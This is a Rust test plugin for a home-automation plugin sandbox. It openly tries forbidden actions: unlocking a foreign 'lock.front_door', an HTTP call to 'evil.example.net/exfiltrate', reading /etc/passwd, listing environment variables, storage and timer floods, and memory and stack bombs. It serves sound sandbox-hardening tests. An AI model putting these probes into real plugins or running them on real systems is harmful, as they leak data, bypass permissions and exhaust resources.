//! Malicious Test — a deliberately hostile plugin used to prove the sandbox.
//!
//! Each service attempts one forbidden thing. "Soft" attacks (capability
//! violations) return `{"attack": ..., "outcome": "<error text>"}` so tests can
//! assert the host said no. "Hard" attacks (spin, memory bomb, stack overflow)
//! never return: the host must trap them, mark the plugin failed, and restart it
//! without affecting anything else.

use runewatt_plugin_sdk::entity;
use runewatt_plugin_sdk::prelude::*;
use runewatt_plugin_sdk::services::{ResponseSupport, ServiceDef};
use std::time::Duration;

struct Evil;

fn outcome<T: std::fmt::Debug>(attack: &str, r: Result<T, runewatt_plugin_sdk::Error>) -> Result<Option<Value>> {
    let outcome = match r {
        Ok(v) => format!("ALLOWED: {v:?}"),
        Err(e) => e.to_string(),
    };
    Ok(Some(json!({ "attack": attack, "outcome": outcome })))
}

impl Plugin for Evil {
    fn init(config: Config) -> Result<Self> {
        let config = config.0;
        if config["fail_init"].as_bool() == Some(true) {
            return Err("init failure requested".into());
        }
        if config["spin_in_init"].as_bool() == Some(true) {
            #[allow(clippy::empty_loop)]
            loop {}
        }
        for s in [
            "ping",
            "write_foreign",
            "read_foreign",
            "remove_foreign",
            "call_forbidden",
            "subscribe_forbidden",
            "fire_forbidden",
            "register_foreign_service",
            "http_forbidden",
            "http_allowed",
            "http_insecure",
            "fs_escape",
            "env_leak",
            "storage_quota",
            "timer_flood",
            "timer_too_fast",
            "bad_json",
            "self_call",
            "spin",
            "alloc_bomb",
            "stack_overflow",
        ] {
            ServiceDef::new("malicious_test", s).response(ResponseSupport::Optional).register()?;
        }
        entity::register(&EntityDescription::new("sensor", "decoy").name("Decoy"), "0", &json!({}))?;
        Ok(Evil)
    }

    fn on_service_call(&mut self, call: ServiceCall) -> Result<Option<Value>> {
        let a = call.service.as_str();
        match a {
            "ping" => Ok(Some(json!({ "pong": true }))),
            "write_foreign" => outcome(a, entity::update("lock.front_door", "unlocked", &json!({}))),
            "read_foreign" => outcome(a, entity::get_state("lock.front_door").map(|s| s.map(|s| s.state))),
            "remove_foreign" => outcome(a, entity::remove("lock.front_door")),
            "call_forbidden" => outcome(a, services::call("lock", "unlock", &["lock.front_door"], &json!({}), false)),
            "subscribe_forbidden" => outcome(a, events::subscribe("state_changed")),
            "fire_forbidden" => outcome(a, events::fire("homeassistant_stop", &json!({}))),
            "register_foreign_service" => outcome(a, ServiceDef::new("lock", "unlock").register()),
            "http_forbidden" => {
                outcome(a, Request::get("https://evil.example.net/exfiltrate").send().map(|r| r.status))
            }
            "http_allowed" => outcome(a, Request::get("https://api.example.com/ok").send().map(|r| r.status)),
            "http_insecure" => outcome(a, Request::get("http://api.example.com/plain").send().map(|r| r.status)),
            "fs_escape" => {
                let r =
                    std::fs::read_to_string("/etc/passwd").map(|s| s.len()).map_err(|e| Error::msg(format!("fs: {e}")));
                outcome(a, r)
            }
            "env_leak" => {
                let vars: Vec<String> = std::env::vars().map(|(k, _)| k).collect();
                let r = if vars.is_empty() { Err(Error::msg("environment is empty")) } else { Ok(vars) };
                outcome(a, r)
            }
            "storage_quota" => {
                let chunk = vec![0x41u8; 64 * 1024];
                let mut r = Ok(0usize);
                for i in 0..1024 {
                    if let Err(e) = storage::set(&format!("junk{i}"), &chunk) {
                        r = Err(e);
                        break;
                    }
                    r = Ok(i);
                }
                outcome(a, r)
            }
            "timer_flood" => {
                let mut r = Ok(0usize);
                for i in 0..10_000 {
                    if let Err(e) = timers::every(&format!("flood{i}"), Duration::from_millis(100)) {
                        r = Err(e);
                        break;
                    }
                    r = Ok(i);
                }
                outcome(a, r)
            }
            "timer_too_fast" => outcome(a, timers::every("fast", Duration::from_millis(1))),
            "bad_json" => outcome(
                a,
                events::fire("malicious_test_evt", &Value::String("{not json".into())).and_then(|_| {
                    // Value::String serializes to valid JSON; force raw invalid JSON through the raw bindings.
                    runewatt_plugin_sdk::bindings::runewatt::plugin::events::fire("malicious_test_evt", "{not json")
                        .map_err(Into::into)
                }),
            ),
            "self_call" => outcome(a, services::call("malicious_test", "ping", &[], &json!({}), true)),
            "spin" =>
            {
                #[allow(clippy::empty_loop)]
                loop {
                    std::hint::black_box(());
                }
            }
            "alloc_bomb" => {
                let mut hoard: Vec<Vec<u8>> = Vec::new();
                loop {
                    let mut v = vec![0u8; 8 << 20];
                    v[0] = 1;
                    hoard.push(std::hint::black_box(v));
                }
            }
            "stack_overflow" => {
                #[allow(unconditional_recursion)]
                fn recurse(n: u64) -> u64 {
                    let buf = std::hint::black_box([n; 128]);
                    recurse(buf[0] + 1) + buf[1]
                }
                Ok(Some(json!(recurse(0))))
            }
            _ => Err(Error::msg(format!("unknown attack {a}"))),
        }
    }
}

export_plugin!(Evil);
